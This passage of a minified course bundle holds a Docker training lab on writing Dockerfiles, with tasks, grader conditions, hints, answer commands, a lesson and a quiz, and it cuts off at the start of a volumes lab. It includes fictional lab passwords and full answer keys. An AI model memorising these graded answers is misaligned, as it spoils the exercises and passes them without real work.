NIST","https://csrc.nist.gov/projects/hash-functions"],clueHtml:"Write a whole digest by hand: show images without shortening their IDs."}]},{schema_version:1,id:"07-dockerfile",title:"Write a Dockerfile",summary:"A recipe for an image. Write one, make it fast and small, keep secrets out of it, and read the errors when it fails.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["docker","dockerfile","build","layers","multi-stage"],objectives:["Write a Dockerfile for a small web program","Order the steps so that the cache helps","Keep secrets and rubbish out of the image","Run the program as a normal user","Build in one stage and ship in another"],standards:{nist:["SP 800-190"],cwe:["CWE-250","CWE-798"],mitre_attack:["T1552.001"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","editor","boxview","guide"],open:["terminal"],banner:!1,notify:{title:"Works on my machine",body:"From Martin: the new board is in ~/board. It works on my laptop, promised. Could you make an image of it? Two older projects, ~/tide and ~/pilot, need help as well.",icon:"report"},files:[{path:"/home/learner/board/app.py",content:`import os
from flask import Flask

app = Flask(__name__)
HARBOUR = os.environ.get("HARBOUR", "Harbourline")

@app.route("/")
def home():
    return f"Berth board of {HARBOUR}, version 1\\n"

@app.route("/health")
def health():
    return "ok\\n"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000)
`},{path:"/home/learner/board/requirements.txt",content:`flask==3.0.3
`},{path:"/home/learner/board/.env",mode:"600",content:`# only for my laptop. Martin
DB_PASSWORD=anchor-Rope-61
`},{path:"/home/learner/board/notes.txt",content:`colours: ask Lily
`},{path:"/home/learner/tide/Dockerfile",content:`FROM alpine:3.20
RUN apk add --no-cache curl
COPPY tide.sh /usr/local/bin/tide.sh
CMD ["tide.sh"]
`},{path:"/home/learner/tide/tide.sh",mode:"644",content:`#!/bin/sh
echo "High water at 14:20"
`},{path:"/home/learner/pilot/Dockerfile",content:`FROM golang:1.23-alpine
WORKDIR /src
COPY . .
RUN go build -o /pilot .
CMD ["/pilot"]
`},{path:"/home/learner/pilot/go.mod",content:`module harbourline.lab/pilot

go 1.23
`},{path:"/home/learner/pilot/main.go",content:`package main

import (
	"fmt"
	"net/http"
)

const version = "1.4"

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintln(w, "pilot", version)
	})
	http.ListenAndServe(":8080", nil)
}
`}],docker:{images:["python:3.12-slim","alpine:3.20","golang:1.23-alpine"],ago:3}},checks:[{id:"write",title:"Write `~/board/Dockerfile`: start from `python:3.12-slim`, work in `/app`, copy everything, install `requirements.txt` with pip, and start `python app.py`",type:"simulated_state",condition:"has(/home/learner/board/Dockerfile, /^FROM\\s+python:3\\.12-slim/m) && has(/home/learner/board/Dockerfile, /^WORKDIR\\s+\\/app/m) && has(/home/learner/board/Dockerfile, /^COPY\\s/m) && has(/home/learner/board/Dockerfile, /^RUN\\s.*pip.*install/m) && has(/home/learner/board/Dockerfile, /^CMD\\s.*python.*app\\.py/m)",see:{t:"A recipe for an image",id:"s-a-recipe-for-an-image"},near:[{k:"if",cond:"has(/home/learner/board/Dockerfile, /^FROM/m) && !has(/home/learner/board/Dockerfile, /^WORKDIR\\s+\\/app/m)",html:"The folder is missing: <code>WORKDIR /app</code>."},{k:"if",cond:"has(/home/learner/board/Dockerfile, /^FROM/m) && !has(/home/learner/board/Dockerfile, /pip.*install/)",html:"The package flask has to be installed: <code>RUN pip install -r requirements.txt</code>."},{k:"if",cond:"has(/home/learner/board/Dockerfile, /^FROM/m) && !has(/home/learner/board/Dockerfile, /^CMD/m)",html:"The last line is missing. What should a container start? <code>CMD [&quot;python&quot;, &quot;app.py&quot;]</code>"},{k:"if",cond:"exists(/home/learner/board/dockerfile)",html:"The file must be called <code>Dockerfile</code>, with a big D."}],hints:["Use <code>nano ~/board/Dockerfile</code>, or the Text Editor. The name has a big D and no ending.","Five lines: FROM, WORKDIR, COPY, RUN, CMD. The lesson has an example that fits.","<code>FROM python:3.12-slim</code>, <code>WORKDIR /app</code>, <code>COPY . .</code>, <code>RUN pip install --no-cache-dir -r requirements.txt</code>, <code>CMD [&quot;python&quot;, &quot;app.py&quot;]</code>, each on its own line."],learnHtml:"The Dockerfile says how the image is made. Each line is one step. The program needs Python, the package flask from <code>requirements.txt</code>, and its own files. At the end stands the command that a container will start.",answer:{cmds:[`printf 'FROM python:3.12-slim\\nWORKDIR /app\\nCOPY . .\\nRUN pip install --no-cache-dir -r requirements.txt\\nCMD ["python", "app.py"]\\n' > ~/board/Dockerfile`]},titleHtml:"Write <code>~/board/Dockerfile</code>: start from <code>python:3.12-slim</code>, work in <code>/app</code>, copy everything, install <code>requirements.txt</code> with pip, and start <code>python app.py</code>"},{id:"build",title:"Build it, and call the image `board:1`",type:"simulated_state",condition:"image(board:1) && imgLike(board:1, Config.Cmd, /app\\.py/)",see:{t:"Build",id:"s-build"},near:[{k:"if",cond:"build-failed",html:"The build has failed. Read the last line of the output. It names the problem, and above it you see the line of your Dockerfile."},{k:"cmd",re:"^docker build -t \\S+ *$",fl:"",html:"The folder is missing. Put a dot at the end for the folder that you are in."}],hints:["You need the option for the name, and the folder.","If you are in the folder, it is only a dot. Do not forget it.","<code>cd ~/board</code>, then <code>docker build -t board:1 .</code>"],learnHtml:"Now the builder reads the recipe and runs it step by step. It gets all files of the folder that you name at the end. This folder is the <strong>context</strong>.",answer:{cmds:["docker build -t board:1 ~/board"]},titleHtml:"Build it, and call the image <code>board:1</code>"},{id:"run",title:"Start a container `board` from it on port 8000 of files01, and open the page with `curl`",type:"simulated_state",condition:"running(board) && web ~ /^200 board \\/ /",see:{t:"Build",id:"s-build"},near:[{k:"if",cond:"box(board) && !running(board)",html:"The container has stopped. <code>docker logs board</code> says why. Remove it, repair, build, and try again."},{k:"if",cond:"running(board) && !web",html:"It runs. Now open the page: <code>curl localhost:8000</code>."}],hints:["As in lab 5: <code>-d</code>, <code>--name</code>, <code>-p</code>.","<code>docker run -d --name board -p 8000:8000 board:1</code>","After that: <code>curl localhost:8000</code>"],learnHtml:"An image proves nothing until it runs. The program listens on port 8000.",answer:{cmds:["docker run -d --name board -p 8000:8000 board:1","curl localhost:8000"]},titleHtml:"Start a container <code>board</code> from it on port 8000 of files01, and open the page with <code>curl</code>"},{id:"secret",title:"Martin had a file `.env` in the folder. Look into your image: which password has everybody now who can pull it?",type:"answer_submitted",prompt:"Password",accept:["anchor-rope-61"],see:{t:"Keep things out",id:"s-keep-things-out"},near:[{k:"ans",v:"db_password",html:"That is the name of the variable. The password stands behind the equals sign."}],hints:["Start a container from your image, only to look around in it.","<code>docker run --rm board:1 ls -a</code>, and then <code>cat</code> for the interesting file.","<code>docker run --rm board:1 cat .env</code> shows <strong>anchor-Rope-61</strong>."],learnHtml:"<code>COPY . .</code> has copied the whole folder. Really the whole folder, with files that begin with a dot. An image is often read by many more people than the server itself.",answer:{v:"anchor-rope-61"},titleHtml:"Martin had a file <code>.env</code> in the folder. Look into your image: which password has everybody now who can pull it?"},{id:"ignore",title:"Keep `.env` out of the image with a file `~/board/.dockerignore`, and build `board:2`",type:"simulated_state",condition:"image(board:2) && notinimg(board:2, /app/.env) && has(/home/learner/board/.dockerignore, /\\.env/)",see:{t:"Keep things out",id:"s-keep-things-out"},near:[{k:"if",cond:"image(board:2) && !notinimg(board:2, /app/.env)",html:"The file is still in board:2. Is <code>.dockerignore</code> in ~/board, and does it contain <code>.env</code>? Then build again."},{k:"if",cond:"has(/home/learner/board/.dockerignore, /\\.env/) && noimage(board:2)",html:"The list is right. Now build <code>board:2</code>."}],hints:["The file lies next to the Dockerfile. One name for each line.","Write <code>.env</code> into it. The notes of Martin may stay outside, too.","<code>echo .env &gt; ~/board/.dockerignore</code>, then <code>docker build -t board:2 ~/board</code>"],learnHtml:"Removing the file in a later step would not help, because it stays in the layer below. It must not get in at all. <code>.dockerignore</code> lists what the builder never sees.",answer:{cmds:["printf '.env\\nnotes.txt\\n' > ~/board/.dockerignore","docker build -t board:2 ~/board"]},titleHtml:"Keep <code>.env</code> out of the image with a file <code>~/board/.dockerignore</code>, and build <code>board:2</code>"},{id:"order",title:"Every small change installs flask again. Copy `requirements.txt` and install first, then copy the rest. Build `board:3`",type:"simulated_state",condition:"image(board:3) && imgLike(board:3, History, /COPY[^\\n]*requirements\\.txt[^\\n]*\\n[\\s\\S]*pip3? install[\\s\\S]*COPY \\. /) && notinimg(board:3, /app/.env)",see:{t:"Use the cache",id:"s-use-the-cache"},near:[{k:"if",cond:"build-failed ~ /requirements/",html:"pip did not find the file. <code>COPY requirements.txt .</code> has to come before the RUN line."},{k:"if",cond:"image(board:3) && !imgLike(board:3, History, /requirements\\.txt[\\s\\S]*pip/)",html:"In board:3 the order is still the old one. Compare with the lesson, and build again."}],hints:["The packages depend on one file only. Copy this one first.","The order is: <code>COPY requirements.txt .</code>, then <code>RUN pip install</code>, then <code>COPY . .</code>","Change the Dockerfile so that <code>COPY requirements.txt .</code> and the RUN line stand above <code>COPY . .</code>, and build with <code>docker build -t board:3 ~/board</code>."],learnHtml:"Docker remembers the result of every step. But if one step has changed, all steps after it run again. At the moment <code>COPY . .</code> stands before pip. So each change of a comma installs all packages again.",answer:{cmds:[`printf 'FROM python:3.12-slim\\nWORKDIR /app\\nCOPY requirements.txt .\\nRUN pip install --no-cache-dir -r requirements.txt\\nCOPY . .\\nCMD ["python", "app.py"]\\n' > ~/board/Dockerfile`,"docker build -t board:3 ~/board"]},titleHtml:"Every small change installs flask again. Copy <code>requirements.txt</code> and install first, then copy the rest. Build <code>board:3</code>"},{id:"cached",title:"Change `version 1` to `version 2` in `app.py`, and build `board:4`. Which word stands in front of the step with pip now?",type:"answer_submitted",prompt:"One word",accept:["cached"],see:{t:"Use the cache",id:"s-use-the-cache"},near:[{k:"ans",v:"run",html:"That is the instruction itself. What stands in front of the number of the step?"}],hints:["<code>nano ~/board/app.py</code>, or <code>sed -i &#39;s/version 1/version 2/&#39; ~/board/app.py</code>","Then <code>docker build -t board:4 ~/board</code>. Look at the line with <code>RUN pip install</code>.","The word is <strong>CACHED</strong>. Only the last COPY ran again."],learnHtml:"Now see what you have won. Change something in the code, build again, and watch the steps.",answer:{v:"cached"},titleHtml:"Change <code>version 1</code> to <code>version 2</code> in <code>app.py</code>, and build <code>board:4</code>. Which word stands in front of the step with pip now?"},{id:"user",title:"The program runs as root. Let it run as the user `nobody`, and note its port 8000 with `EXPOSE`. Build `board:5`",type:"simulated_state",condition:"image(board:5) && imgLike(board:5, Config.User, /^(nobody|65534)/) && imgLike(board:5, Config.ExposedPorts, /8000/)",see:{t:"Not as root",id:"s-not-as-root"},near:[{k:"if",cond:"build-failed ~ /pip/",html:"If USER stands before pip, nobody may not install anything. Move USER down."},{k:"if",cond:"image(board:5) && !imgLike(board:5, Config.ExposedPorts, /8000/)",html:"The user is right. The note about the port is missing: <code>EXPOSE 8000</code>."}],hints:["Both lines belong near the end, after the installation.","<code>EXPOSE 8000</code> and <code>USER nobody</code>, before the CMD line.","Add both lines, and <code>docker build -t board:5 ~/board</code>"],learnHtml:"Without another line, everything runs as root, also your program. It does not need that. Nearly every base image has the user <code>nobody</code>, who may do almost nothing. <code>EXPOSE</code> is a note for people and tools about the port.",answer:{cmds:[`printf 'FROM python:3.12-slim\\nWORKDIR /app\\nCOPY requirements.txt .\\nRUN pip install --no-cache-dir -r requirements.txt\\nCOPY . .\\nEXPOSE 8000\\nUSER nobody\\nCMD ["python", "app.py"]\\n' > ~/board/Dockerfile`,"docker build -t board:5 ~/board"]},titleHtml:"The program runs as root. Let it run as the user <code>nobody</code>, and note its port 8000 with <code>EXPOSE</code>. Build <code>board:5</code>"},{id:"health",title:"Replace the container `board` by one from `board:5`. Who runs the program now? Check with `docker exec board id`",type:"simulated_state",condition:"running(board) && exec == board && boxLike(board, Config.Image, /board:5/) && boxLike(board, Config.User, /nobody|65534/)",see:{t:"Not as root",id:"s-not-as-root"},near:[{k:"if",cond:"running(board) && boxLike(board, Config.Image, /board:[1-4]$/)",html:"This container still comes from an older image. Remove it, and start one from <code>board:5</code>."},{k:"if",cond:"running(board) && boxLike(board, Config.Image, /board:5/)",html:"The new one is running. Now ask who runs in it: <code>docker exec board id</code>."}],hints:["The name and the port are taken, until the old one is gone.","<code>docker rm -f board</code>, then the same <code>docker run</code> with <code>board:5</code>.","<code>docker rm -f board</code>, <code>docker run -d --name board -p 8000:8000 board:5</code>, <code>docker exec board id</code>"],learnHtml:"An image does not change containers that are running. The old container still uses <code>board:1</code>, with root and with the password. Replace it, and check who is in it.",answer:{cmds:["docker rm -f board","docker run -d --name board -p 8000:8000 board:5","docker exec board id"]},titleHtml:"Replace the container <code>board</code> by one from <code>board:5</code>. Who runs the program now? Check with <code>docker exec board id</code>"},{id:"typo",title:"Now `~/tide`. Its Dockerfile has a mistake. Read the error, repair it, and build `tide:1`",type:"simulated_state",condition:"image(tide:1)",see:{t:"Build",id:"s-build"},near:[{k:"if",cond:"build-failed ~ /unknown instruction/",html:"The message names the line and the word. Did you mean COPY?"}],hints:["Try to build it first: <code>docker build -t tide:1 ~/tide</code>","Line 3: unknown instruction. Correct the word in the Dockerfile.","COPPY must be <strong>COPY</strong>. Then build again."],learnHtml:"Somebody wrote this Dockerfile in a hurry. The builder tells you the line and even has an idea what was meant. Get used to reading these messages: they are better than their reputation.",answer:{cmds:["sed -i 's/COPPY/COPY/' ~/tide/Dockerfile","docker build -t tide:1 ~/tide"]},titleHtml:"Now <code>~/tide</code>. Its Dockerfile has a mistake. Read the error, repair it, and build <code>tide:1</code>"},{id:"exec",title:"`docker run --rm tide:1` still fails. Repair that as well, and build again, until it prints the tide",type:"simulated_state",condition:"image(tide:1) && typed(/^(sudo )?docker (container )?run( +-\\S+)* +tide(:1)? *$/)",see:{t:"Not as root",id:"s-not-as-root"},near:[{k:"if",cond:"mode(/home/learner/tide/tide.sh, 755)",html:"The file is right now. But the image still has the old copy. Build again, then run."},{k:"cmd",re:"docker run (?!.*--rm).*tide",fl:"",html:"The file is in the right folder. Look at its rights: <code>docker run --rm tide:1 ls -l /usr/local/bin</code>."}],hints:["<code>ls -l ~/tide</code> shows the rights of the script. An x is missing.","<code>chmod +x ~/tide/tide.sh</code>, build again, run again. Or use <code>COPY --chmod=755</code> in the Dockerfile.","<code>chmod +x ~/tide/tide.sh</code>, <code>docker build -t tide:1 ~/tide</code>, <code>docker run --rm tide:1</code>"],learnHtml:"The container does not start: <code>executable file not found in $PATH</code>. But the file is there! The builder has copied it with its rights, and files that may not be executed are skipped in the search. You can repair the file, or the recipe.",answer:{cmds:["chmod +x ~/tide/tide.sh","docker build -t tide:1 ~/tide","docker run --rm tide:1"]},titleHtml:"<code>docker run --rm tide:1</code> still fails. Repair that as well, and build again, until it prints the tide"},{id:"multi",title:"`~/pilot` is a program in Go. Its image contains the whole compiler. Build it in two stages, so that `pilot:2` is smaller than 25 MB",type:"simulated_state",condition:"image(pilot:2) && imgmb(pilot:2, 25) && inimgLike(pilot:2, /pilot, /ELF/) || image(pilot:2) && imgmb(pilot:2, 25) && inimgLike(pilot:2, /usr/local/bin/pilot, /ELF/)",see:{t:"Two stages",id:"s-two-stages"},near:[{k:"if",cond:"image(pilot:2) && !imgmb(pilot:2, 25)",html:"pilot:2 still contains the compiler. The last stage must begin with a small base, and copy only <code>/pilot</code> from the first one."},{k:"if",cond:"image(pilot:1) && noimage(pilot:2)",html:"Good, that is the large one for comparison. Now two stages, and the name pilot:2."}],hints:["Give the first stage a name: <code>FROM golang:1.23-alpine AS build</code>. Then write a second FROM.","<code>COPY --from=build /pilot /pilot</code> fetches the result from the first stage. CMD belongs into the second stage.","Add at the end <code>FROM alpine:3.20</code>, <code>COPY --from=build /pilot /pilot</code>, <code>USER nobody</code>, <code>CMD [&quot;/pilot&quot;]</code>. Then <code>docker build -t pilot:2 ~/pilot</code>"],learnHtml:"The program in Go is about 9 MB. The image is more than 300 MB, because the compiler, its sources and its cache are in there, too. In a second stage, you begin again with a small base, and take over only the finished program.",answer:{cmds:[`printf 'FROM golang:1.23-alpine AS build\\nWORKDIR /src\\nCOPY . .\\nRUN go build -o /pilot .\\n\\nFROM alpine:3.20\\nCOPY --from=build /pilot /pilot\\nUSER nobody\\nCMD ["/pilot"]\\n' > ~/pilot/Dockerfile`,"docker build -t pilot:2 ~/pilot"]},titleHtml:"<code>~/pilot</code> is a program in Go. Its image contains the whole compiler. Build it in two stages, so that <code>pilot:2</code> is smaller than 25 MB"}],flags:[],quiz:[{id:"q1",prompt:"When does the command after `RUN` run, and when the one after `CMD`?",options:["Both during the build, one after the other","RUN at the start, CMD during the build","Both when the container starts","RUN during the build, CMD at the start"],correct:3,explanation:"RUN changes the image and makes a layer. CMD is only noted, as the default command for later.",promptHtml:"When does the command after <code>RUN</code> run, and when the one after <code>CMD</code>?",optionsHtml:["Both during the build, one after the other","RUN at the start, CMD during the build","Both when the container starts","RUN during the build, CMD at the start"],explHtml:"RUN changes the image and makes a layer. CMD is only noted, as the default command for later."},{id:"q2",prompt:"Why do you copy `requirements.txt` before the rest of the program?",options:["pip needs an empty folder to install into","The order makes no difference, it is only a habit of many people","So that the installed packages stay in the cache","It makes the image safer against attacks"],correct:2,explanation:"As soon as one step has changed, all later steps run again. What changes often belongs at the end.",promptHtml:"Why do you copy <code>requirements.txt</code> before the rest of the program?",optionsHtml:["pip needs an empty folder to install into","The order makes no difference, it is only a habit of many people","So that the installed packages stay in the cache","It makes the image safer against attacks"],explHtml:"As soon as one step has changed, all later steps run again. What changes often belongs at the end."},{id:"q3",prompt:"You copy a key into the image, use it, and delete it in the next step. Is it safe?",options:["Yes, if the repository of the image is private","No, but only if somebody else built the image","Yes, a deleted file is gone from the image","No, it is still in the earlier layer"],correct:3,explanation:"Layers are only added. Use `RUN --mount=type=secret` for secrets that are needed during the build.",promptHtml:"You copy a key into the image, use it, and delete it in the next step. Is it safe?",optionsHtml:["Yes, if the repository of the image is private","No, but only if somebody else built the image","Yes, a deleted file is gone from the image","No, it is still in the earlier layer"],explHtml:"Layers are only added. Use <code>RUN --mount=type=secret</code> for secrets that are needed during the build."},{id:"q4",prompt:"What does `EXPOSE 8000` do?",options:["It starts a web server on port 8000","It opens port 8000 for everybody","It only notes which port is used","It closes all ports except 8000"],correct:2,explanation:"It helps people and tools. Publishing still needs `-p`. `docker run -P` publishes all noted ports on random ports of the host.",promptHtml:"What does <code>EXPOSE 8000</code> do?",optionsHtml:["It starts a web server on port 8000","It opens port 8000 for everybody","It only notes which port is used","It closes all ports except 8000"],explHtml:"It helps people and tools. Publishing still needs <code>-p</code>. <code>docker run -P</code> publishes all noted ports on random ports of the host."},{id:"q5",prompt:"What is the use of a second `FROM` in a Dockerfile?",options:["Two images are merged into a larger one","The second image is used when the first one fails","The image is downloaded twice, to compare it","A new stage of the build begins, on its own base"],correct:3,explanation:"The compiler stays behind in the first stage. The final image is smaller, and has fewer things that could be attacked.",promptHtml:"What is the use of a second <code>FROM</code> in a Dockerfile?",optionsHtml:["Two images are merged into a larger one","The second image is used when the first one fails","The image is downloaded twice, to compare it","A new stage of the build begins, on its own base"],explHtml:"The compiler stays behind in the first stage. The final image is smaller, and has fewer things that could be attacked."}],groups:[{title:"From a folder to an image",checks:["write","build","run"]},{title:"Clean and fast",checks:["secret","ignore","order","cached","user","health"]},{title:"Repair what others wrote",checks:["typo","exec"]},{title:"Ship only the result",checks:["multi"]}],walk:`<ol>
<li><code>nano ~/board/Dockerfile</code>, with the five lines from the first example</li>
<li><code>docker build -t board:1 ~/board</code></li>
<li><code>docker run -d --name board -p 8000:8000 board:1</code>, <code>curl localhost:8000</code></li>
<li><code>docker run --rm board:1 cat .env</code>: anchor-Rope-61</li>
<li><code>echo .env &gt; ~/board/.dockerignore</code>, <code>docker build -t board:2 ~/board</code></li>
<li>Dockerfile: <code>COPY requirements.txt .</code> and <code>RUN pip install</code> before <code>COPY . .</code>. <code>docker build -t board:3 ~/board</code></li>
<li>Change <code>app.py</code>, <code>docker build -t board:4 ~/board</code>: CACHED</li>
<li>Add <code>EXPOSE 8000</code> and <code>USER nobody</code> before CMD. <code>docker build -t board:5 ~/board</code></li>
<li><code>docker rm -f board</code>, <code>docker run -d --name board -p 8000:8000 board:5</code>, <code>docker exec board id</code></li>
<li>In <code>~/tide/Dockerfile</code>, COPPY becomes COPY. <code>docker build -t tide:1 ~/tide</code></li>
<li>The script may not be executed. <code>chmod +x ~/tide/tide.sh</code>, build again, <code>docker run --rm tide:1</code></li>
<li>The example with two stages, <code>docker build -t pilot:2 ~/pilot</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The instructions of a Dockerfile</li>
<li>How to make builds fast with the cache</li>
<li>How to keep secrets out of an image, and root out of the container</li>
<li>How to read build errors</li>
<li>How to ship only the result with two stages</li>
</ul>
<h2 id="s-a-recipe-for-an-image">A recipe for an image</h2>
<p>A <strong>Dockerfile</strong> is a text file with the steps that make an image. You can read it, check it, keep it together with the code, and repeat it.</p>
<pre><code>FROM python:3.12-slim
WORKDIR /app
COPY . .
RUN pip install --no-cache-dir -r requirements.txt
CMD [&quot;python&quot;, &quot;app.py&quot;]
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Instruction</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>FROM image</code></td>
<td>The base to start from. Always the first one</td>
</tr>
<tr>
<td><code>WORKDIR /app</code></td>
<td>Goes into this folder, and makes it if needed</td>
</tr>
<tr>
<td><code>COPY from to</code></td>
<td>Copies files from your project into the image</td>
</tr>
<tr>
<td><code>RUN command</code></td>
<td>Runs a command <strong>while building</strong>. The result becomes a layer</td>
</tr>
<tr>
<td><code>ENV KEY=value</code></td>
<td>A variable that containers will have</td>
</tr>
<tr>
<td><code>ARG name</code></td>
<td>A value only for the build: <code>--build-arg name=value</code></td>
</tr>
<tr>
<td><code>EXPOSE 8000</code></td>
<td>A note: the program listens on this port. It opens nothing</td>
</tr>
<tr>
<td><code>USER nobody</code></td>
<td>From here on, and in the container, this user</td>
</tr>
<tr>
<td><code>HEALTHCHECK CMD ...</code></td>
<td>A test that docker repeats while the container runs</td>
</tr>
<tr>
<td><code>CMD [&quot;program&quot;, &quot;argument&quot;]</code></td>
<td>What a <strong>container</strong> starts, unless you say something else</td>
</tr>
<tr>
<td><code>ENTRYPOINT [&quot;program&quot;]</code></td>
<td>The fixed program. <code>CMD</code> then holds its default arguments</td>
</tr>
</tbody></table></div>
<p>Write <code>CMD</code> with brackets and quotes. Without them, docker puts a shell around your program, and then the signal of <code>docker stop</code> does not reach it.</p>
<h2 id="s-build">Build</h2>
<pre><code>docker build -t board:1 .
</code></pre>
<p><code>-t</code> gives the name and tag. The dot is the <strong>build context</strong>: the folder whose files are sent to the builder. <code>COPY</code> can only take files from there.</p>
<p>In the output, every step has a number, <code>[3/5]</code>. If a step fails, the builder stops and shows the line in the Dockerfile, with the output of the command above it. <strong>Read the last line first.</strong></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Message</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>unknown instruction: COPPY (did you mean COPY?)</code></td>
<td>A spelling mistake</td>
</tr>
<tr>
<td><code>&quot;/x.txt&quot;: not found</code></td>
<td>The file is not in the context, or <code>.dockerignore</code> hides it</td>
</tr>
<tr>
<td><code>process &quot;/bin/sh -c ...&quot; did not complete successfully: exit code: 127</code></td>
<td>The command of this RUN was not found</td>
</tr>
</tbody></table></div>
<h2 id="s-use-the-cache">Use the cache</h2>
<p>Docker keeps the result of every step. If the step and its files have not changed, it takes the old result, and prints <code>CACHED</code>. As soon as one step has changed, <strong>all steps after it</strong> run again.</p>
<p>So sort the steps by how often they change. First the list of packages and their installation, at the end your code:</p>
<pre><code>COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY . .
</code></pre>
<p>Now a change in <code>app.py</code> does not install the packages again.</p>
<h2 id="s-keep-things-out">Keep things out</h2>
<p><code>COPY . .</code> copies everything: notes, old versions, the folder <code>.git</code>, and files with passwords. List what should stay outside in a file <strong><code>.dockerignore</code></strong>, next to the Dockerfile:</p>
<pre><code>.env
.git
*.log
notes.txt
</code></pre>
<p>Deleting a file in a later step does not help. It stays in the layer below, and everybody who has the image can take it out. If a build needs a password, pass it for one step only:</p>
<pre><code>RUN --mount=type=secret,id=token  cat /run/secrets/token ...
docker build --secret id=token,src=token.txt .
</code></pre>
<p>And if a secret was in an image that others could pull, it is no longer a secret. Change it.</p>
<h2 id="s-not-as-root">Not as root</h2>
<p>Without a <code>USER</code> line, the program runs as root. If somebody breaks in, they are root in the container, and one mistake away from the host. Most programs do not need it.</p>
<ul>
<li><code>USER nobody</code>: a user with no rights, who exists in most images</li>
<li><code>RUN useradd --system app</code> and <code>USER app</code>: a user of your own, in Debian images. In Alpine: <code>RUN adduser -S app</code></li>
</ul>
<p>Put <code>USER</code> after the steps that need root, like installing packages. A normal user can use port 8000, but in many setups no port below 1024.</p>
<p>Files keep their rights when they are copied. A script without the right to be executed is not found in the PATH, and docker says <code>executable file not found in $PATH</code>. Give it the right with <code>RUN chmod +x /usr/local/bin/x.sh</code>, or <code>COPY --chmod=755 x.sh /usr/local/bin/</code>.</p>
<h2 id="s-two-stages">Two stages</h2>
<p>To build a program in Go, C or Java you need a compiler. To run it, you do not. With a second <code>FROM</code>, a new stage begins with a fresh, small base, and you copy only the result:</p>
<pre><code>FROM golang:1.23-alpine AS build
WORKDIR /src
COPY . .
RUN go build -o /pilot .

FROM alpine:3.20
COPY --from=build /pilot /pilot
USER nobody
CMD [&quot;/pilot&quot;]
</code></pre>
<p>The final image contains only the last stage. This is called a <strong>multi-stage build</strong>.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/reference/dockerfile/" target="_blank" rel="noopener noreferrer">Dockerfile reference</a></li>
<li><a href="https://docs.docker.com/build/building/best-practices/" target="_blank" rel="noopener noreferrer">Building best practices</a></li>
<li><a href="https://docs.docker.com/build/building/secrets/" target="_blank" rel="noopener noreferrer">Build secrets</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"whalesay",title:"The whale that talks",story:"For years, the first image that people built in Docker's own tutorial was a joke: docker-whale. It was made from docker/whalesay, a version of cowsay with a whale instead of the cow, plus the program fortune. So millions of first images did nothing but let a whale say something clever.",clue:"Look for the image `docker/whalesay`.",when:"tried(/whalesay/i)",link:["whalesay on Docker Hub","https://hub.docker.com/r/docker/whalesay/"],clueHtml:"Look for the image <code>docker/whalesay</code>."},{id:"worksonmymachine",title:"Officially certified",story:"There is a certificate for programmers called Works on My Machine. In 2007, the blogger Jeff Atwood spread it, with a golden badge. The rules: compile your code once, start it, do not test more. And a joke about Docker says: it works on your machine? Then we will ship your machine.",clue:"Say the famous excuse aloud in a file or on the screen: echo that it `works on my machine`.",when:"tried(/works on my machine/i)",link:["The certification program","https://blog.codinghorror.com/the-works-on-my-machine-certification-program/"],clueHtml:"Say the famous excuse aloud in a file or on the screen: echo that it <code>works on my machine</code>."},{id:"heredoc",title:"A build inside a build",story:"You can build an image without any Dockerfile on the disk. With a dash instead of the folder, docker reads the recipe from the keyboard: echo 'FROM alpine' | docker build -. It is the shortest useful Dockerfile there is, one line and two words.",clue:"Pipe a recipe with one line into `docker build -`.",when:"typed(/\\| *docker (image )?build .*-( |$)/)",clueHtml:"Pipe a recipe with one line into <code>docker build -</code>."}]},{schema_version:1,id:"08-volumes",title:"Data that must stay",summary:"Containers come and go, data must not. Lose a database once on purpose, then use volumes and bind mounts, and make a backup.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["docker","volumes","bind mounts","postgres","backup"],objectives:["Keep the data of a database in a volume","Give a container files of the host","Give only the rights that are needed","Back up a volume"],standards:{nist:["SP 800-190","SP 800-34 Rev. 1"],cis:["Control 11"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","boxview","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"Where did the ships go?",body:"From Lily: somebody updated the database container last month, and all ships were gone. Please find out how that can happen, and set it up so that it never happens again.",icon:"report"},files:[{path:"/home/learner/ships.sql",content:`CREATE TABLE ships (id int, name text, berth int);
INSERT INTO ships VALUES (1, 'Aurora', 4), (2, 'Nordlys', 2), (3, 'Fulmar', 1), (4, 'Skua', 3);
`},{path:"/home/learner/site/index.html",content:`<h1>Tide table</h1>
<p>version 1</p>
`},{path:"/home/learner/reports",dir:!0}],docker:{images:["postgres:16-alpine","nginx:1.27-alpine","alpine:3.20"],run:["docker run -d --name db -e POSTGRES_PASSWORD=quay-88 postgres:16-alpine","docker exec db psql -U postgres -c 'create table ships (id int, name text, berth int)'",`docker exec db psql -U postgres -c "insert into ships values (1, 'Aurora', 4), (2, 'Nordlys', 2), (3, 'Fulmar', 1)"`],ago:5}},checks:[{id:"count",title:"The container `db` runs PostgreSQL. How many ships are in its table `ships`?",detail:'`docker exec db psql -U postgres -c "select * from ships"`',type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"A container forgets",id:"s-a-container-forgets"},near:[{k:"ans",v:"4",html:"Four are in the file ships.sql. How many are in the database?"}],hints:["Copy the command from the task.","Count the lines, or read the last one.","There are <strong>3</strong> ships: Aurora, Nordlys and Fulmar."],learnHtml:"<code>psql</code> is the client of PostgreSQL. It is inside the image, so you can use it with <code>docker exec</code>. The SQL command <code>select * from ships</code> prints the whole table.",answer:{v:"3"},titleHtml:"The container <code>db</code> runs PostgreSQL. How many ships are in its table <code>ships</code>?",detailHtml:"<code>docker exec db psql -U postgres -c &quot;select * from ships&quot;</code>"},{id:"lose",title:"Do what Lily's colleague did: remove `db`, start a new one with the same command, and ask again. What does PostgreSQL say about 